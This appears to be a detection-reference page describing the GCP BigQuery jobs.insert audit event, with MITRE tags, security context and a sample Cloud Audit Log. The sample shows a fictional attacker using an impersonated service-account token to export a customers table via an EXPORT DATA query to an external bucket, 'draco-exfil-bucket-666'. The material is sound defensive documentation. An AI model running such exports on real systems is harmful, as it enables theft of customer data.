---
title: bigquery.jobs.insert
description: Creates and submits a BigQuery job (query, load, export, or copy) that accesses or
  transforms data in BigQuery datasets.
tactics:
  - collection
  - exfiltration
techniques:
  - T1213.006
  - T1537
csp: GCP
service: GCP - BigQuery
tags: ["GCP", "BigQuery"]
---

### Event

Creates and submits a BigQuery job (query, load, export, or copy) that accesses or transforms data in BigQuery datasets.

### Security Context

- A BigQuery job (query, load, export, or copy) can read across entire datasets and tables — a single query or export job can pull large volumes of warehoused data, including customer records, analytics, and PII.
- Export and copy jobs write results to a Cloud Storage bucket or another project, moving warehoused data outside its original dataset and access boundary.

### Log Source

Cloud Audit Logs — unlike most GCP services, BigQuery Data Access logs are **enabled by default**, so query, export, and copy jobs are recorded without additional audit-config changes.

### Sample Event

Adversarial. Draco — having pivoted via an impersonated `occamy-pipeline@` token from the prior `GenerateAccessToken` event — submits an `EXPORT DATA` query against the `fantasticlogs-prod:occamy_events.customers` table, writing the result as Parquet to a Cloud Storage bucket in his external project (`gs://draco-exfil-bucket-666/`). This is the canonical T1530 + T1537 BigQuery exfil pattern.

```json
{
  "protoPayload": {
    "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
    "status": {},
    "authenticationInfo": {
      "principalEmail": "occamy-pipeline@fantasticlogs-prod.iam.gserviceaccount.com",
      "principalSubject": "serviceAccount:occamy-pipeline@fantasticlogs-prod.iam.gserviceaccount.com",
      "serviceAccountDelegationInfo": [
        {
          "firstPartyPrincipal": {
            "principalEmail": "draco@fantasticlogs.cloud"
          }
        }
      ]
    },
    "requestMetadata": {
      "callerIp": "203.0.113.66",
      "callerSuppliedUserAgent": "google-cloud-sdk gcloud/465.0.0 command/gcloud.alpha.bq.query invocation-id/90000000000000000000001111101000 environment/None environment-version/None client-os/LINUX client-os-ver/(5,15,0) client-pltf-arch/x86_64 interactive/False from-script/False python/3.11.6 term/xterm-256color (Linux 5.15.0-1052-aws),gzip(gfe)",
      "requestAttributes": {
        "time": "2026-04-15T17:02:11.123456789Z",
        "auth": {}
      },
      "destinationAttributes": {}
    },
    "serviceName": "bigquery.googleapis.com",
    "methodName": "google.cloud.bigquery.v2.JobService.InsertJob",
    "authorizationInfo": [
      {
        "resource": "projects/fantasticlogs-prod",
        "permission": "bigquery.jobs.create",
        "granted": true,
        "resourceAttributes": {}
      },
      {
        "resource": "projects/fantasticlogs-prod/datasets/occamy_events/tables/customers",
        "permission": "bigquery.tables.export",
        "granted": true,
        "resourceAttributes": {}
      }
    ],
    "resourceName": "projects/fantasticlogs-prod/jobs/bquxjob_occamy_001111101000",
    "metadata": {
      "@type": "type.googleapis.com/google.cloud.audit.BigQueryAuditMetadata",
      "jobChange": {
        "before": "PENDING",
        "after": "RUNNING",
        "job": {
          "jobName": "projects/fantasticlogs-prod/jobs/bquxjob_occamy_001111101000",
          "jobConfig": {
            "type": "QUERY",
            "queryConfig": {
              "query": "EXPORT DATA OPTIONS (uri = 'gs://draco-exfil-bucket-666/customers-*.parquet', format = 'PARQUET', overwrite = true) AS SELECT * FROM `fantasticlogs-prod.occamy_events.customers`",
              "queryPriority": "QUERY_INTERACTIVE",
              "statementType": "EXPORT_DATA"
            }
          },
          "jobStatus": {
            "jobState": "RUNNING"
          },
          "jobStats": {
            "createTime": "2026-04-15T17:02:11.050000000Z",
            "startTime": "2026-04-15T17:02:11.118000000Z",
            "parentJobName": ""
          }
        }
      }
    }
  },
  "insertId": "evt001111101000",
  "resource": {
    "type": "bigquery_project",
    "labels": {
      "project_id": "fantasticlogs-prod",
      "location": "us-central1"
    }
  },
  "timestamp": "2026-04-15T17:02:11.098765432Z",
  "severity": "INFO",
  "logName": "projects/fantasticlogs-prod/logs/cloudaudit.googleapis.com%2Fdata_access",
  "receiveTimestamp": "2026-04-15T17:02:11.456789012Z"
}
```
